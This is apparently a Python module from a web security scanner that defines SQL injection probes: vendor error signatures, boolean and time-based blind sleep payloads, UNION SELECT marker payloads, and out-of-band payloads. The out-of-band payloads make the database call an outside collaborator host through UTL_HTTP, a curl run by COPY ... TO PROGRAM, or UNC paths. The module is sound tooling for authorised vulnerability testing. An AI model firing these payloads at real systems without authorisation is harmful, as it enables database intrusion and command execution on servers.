"""SQL injection payloads and error signatures."""

from __future__ import annotations

import re

# Vendor error strings that appear when a stray quote breaks a SQL statement.
# Deliberately specific to keep false positives near zero.
SQL_ERROR_SIGNATURES: tuple[re.Pattern[str], ...] = tuple(
    re.compile(p, re.IGNORECASE)
    for p in (
        r"you have an error in your sql syntax",
        r"warning:\s*mysql",
        r"mysql_fetch_",
        r"unclosed quotation mark after the character string",
        r"quoted string not properly terminated",
        r"pg_query\(\)|pg_exec\(\)",
        r"postgresql.{0,20}error",
        r"psql:.*error",
        r"ora-\d{5}",
        r"sqlite3?::|sqlite_error|sqlite3\.operationalerror",
        r"sqlstate\[",
        r"odbc sql server driver",
        r"microsoft ole db provider for sql server",
        r"native client.*error",
        r"syntax error at or near",
    )
)

# A stray single quote — the classic error-based trigger — and its balanced,
# harmless counterpart used to confirm the error is quote-driven.
QUOTE = "'"
BALANCED_QUOTE = "''"

# Boolean pairs. Each is (true_suffix, false_suffix). We try a string-context pair
# and a numeric-context pair so verification can reproduce the differential.
BOOLEAN_PAIRS: tuple[tuple[str, str], ...] = (
    ("' AND '1'='1", "' AND '1'='2"),
    (" AND 1=1", " AND 1=2"),
)


def has_sql_error(text: str) -> str | None:
    for sig in SQL_ERROR_SIGNATURES:
        m = sig.search(text)
        if m:
            return m.group(0)
    return None


# ---------------------------------------------------------------- time-based blind
# A delay long enough to clear network jitter but not stall the scan. The injection
# only delays the response when it actually executes, so non-vulnerable inputs stay
# fast — time-based probing is cheap except on a real hit.
TIME_DELAY_SECONDS = 4
#: A second, shorter sleep used to confirm the delay is attacker-controlled: the same
#: payload with a different number, so a scan can show the response time tracks it
#: (detection.checks.sqli._confirm_scaling). Distinct enough from TIME_DELAY_SECONDS
#: that network jitter cannot blur the two.
CONFIRM_DELAY_SECONDS = 2


def time_payloads(delay: int) -> tuple[str, ...]:
    """Per-vendor sleep payloads in string and numeric contexts.

    Ordered robust-first. A bare ``AND SLEEP(n)`` only sleeps *once per row the WHERE
    clause matches*, so on a login or search field — where the opening quote closes the
    string to empty and no row matches — it never fires and the injection is missed
    (observed on a client engagement, 2026-11-28). The derived-table forms
    ``(SELECT ... FROM (SELECT SLEEP(n))x)`` evaluate SLEEP once while the FROM clause
    is resolved, regardless of how many rows match, so they fire even on a no-match
    input. They are tried first; the row-dependent forms are kept for inputs that do
    land on a matching row and for the stacked-query vendors."""
    return (
        # Row-independent: fire even when the injected value matches no row.
        f"' AND (SELECT 1 FROM (SELECT SLEEP({delay}))x)-- -",   # MySQL, string context
        f" AND (SELECT 1 FROM (SELECT SLEEP({delay}))x)",         # MySQL, numeric context
        f"'||(SELECT SLEEP({delay}))||'",                          # MySQL, concat subquery
        f"' AND (SELECT 1 FROM PG_SLEEP({delay}))-- -",           # PostgreSQL, derived table
        # Row-dependent / stacked: kept for matching-row and multi-statement contexts.
        f"' AND SLEEP({delay})-- -",                              # MySQL, string context
        f" AND SLEEP({delay})",                                    # MySQL, numeric context
        f"'; SELECT pg_sleep({delay})-- -",                       # PostgreSQL, stacked
        f"'; WAITFOR DELAY '0:0:{delay}'-- -",                    # MSSQL, stacked
    )


def zero_delay(payload: str, delay: int) -> str:
    """Turn a time payload into its zero-delay control (proves the delay is ours)."""
    return payload.replace(f"({delay})", "(0)").replace(f"'0:0:{delay}'", "'0:0:0'")


# ----------------------------------------------------------------------- UNION-based
def union_payloads(marker_a: str, marker_b: str, max_columns: int = 5) -> tuple[str, ...]:
    """UNION SELECT payloads that SELECT the concatenation of two markers.

    The needle we look for is ``marker_a + marker_b`` — a string that never appears
    in the payload we send (the two halves are always separated by concat syntax).
    A database that executes the UNION joins them; so does a page that echoes the
    input after stripping quotes, pipes or plus signs (a URL sanitiser on a "go back"
    link does). The check tells the two apart with a control the database cannot run
    (``checks.sqli._beyond_echo``). Concat syntax is tried per vendor, with the
    expression placed in every column so any rendered column reveals it."""
    exprs = (
        f"CONCAT('{marker_a}','{marker_b}')",  # MySQL
        f"'{marker_a}'||'{marker_b}'",          # PostgreSQL / Oracle / SQLite
        f"'{marker_a}'+'{marker_b}'",           # MSSQL
    )
    out: list[str] = []
    for expr in exprs:
        for n in range(1, max_columns + 1):
            cols = ",".join([expr] * n)
            out.append(f"' UNION SELECT {cols}-- -")
            out.append(f" UNION SELECT {cols}-- -")
    return tuple(out)


# --------------------------------------------------------------- out-of-band (OOB)
def oob_payloads(base: str, token: str, host: str) -> tuple[str, ...]:
    """Payloads that make the database itself reach out to our collaborator — proof
    of injection with no in-band signal. Vendor-specific; only DBs that can make the
    relevant outbound call (Oracle UTL_HTTP, PostgreSQL COPY…PROGRAM, MySQL/MSSQL UNC
    on Windows) will fire, and only against infrastructure we control.

    The collaborator URL is ``{base}/{token}`` and attribution is by ``token``. The
    token is **never** placed next to the base as one contiguous URL: the HTTP
    payloads append it by SQL concatenation (Oracle ``||``) or shell expansion (the
    PostgreSQL ``curl``), so a plain URL fetcher that lifted a URL substring out of
    the parameter would reach ``{base}`` with no token and go unattributed. Nor can
    stripping punctuation join them: a word always stands between the base's ``/``
    and the token (``TRIM``, ``echo``), and a filter that drops quotes, pipes,
    spaces or backticks leaves letters where they are. Only a
    database that *executes* the expression assembles ``{base}/{token}`` and calls
    back — which is what keeps a generic server-side fetch (SSRF) from being read as
    blind SQL injection. The UNC payloads carry no token: the HTTP collaborator cannot
    see them, and they wait on the DNS-based collaborator (PLAN §5)."""
    return (
        # Oracle — HTTP fetch; the ` || ` with surrounding spaces breaks any greedy
        # URL match before the token, so only SQL concatenation reaches {base}/{token}.
        # The token sits inside TRIM(): a page that strips quotes, pipes and spaces
        # from the value before fetching a URL out of it would otherwise join
        # '{base}/' and '{token}' itself. Stripping punctuation cannot remove the
        # letters of TRIM, so only a database that evaluates it gets the bare token.
        f"' || UTL_HTTP.REQUEST('{base}/' || TRIM('{token}')) || '",
        f"'; SELECT UTL_HTTP.REQUEST('{base}/' || TRIM('{token}')) FROM dual-- -",
        # PostgreSQL — shell out to curl; the token is produced by `echo` so it is not
        # part of any URL literal in the parameter, only assembled when the shell runs.
        f"'; COPY (SELECT '') TO PROGRAM 'curl {base}/`echo {token}`'-- -",
        # MySQL — UNC path load triggers an outbound lookup for {host} (Windows).
        f"' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\','{host}','\\\\a'))-- -",
        # MSSQL — UNC directory listing triggers an outbound lookup for {host}.
        f"'; EXEC master..xp_dirtree '\\\\{host}\\a'-- -",
    )
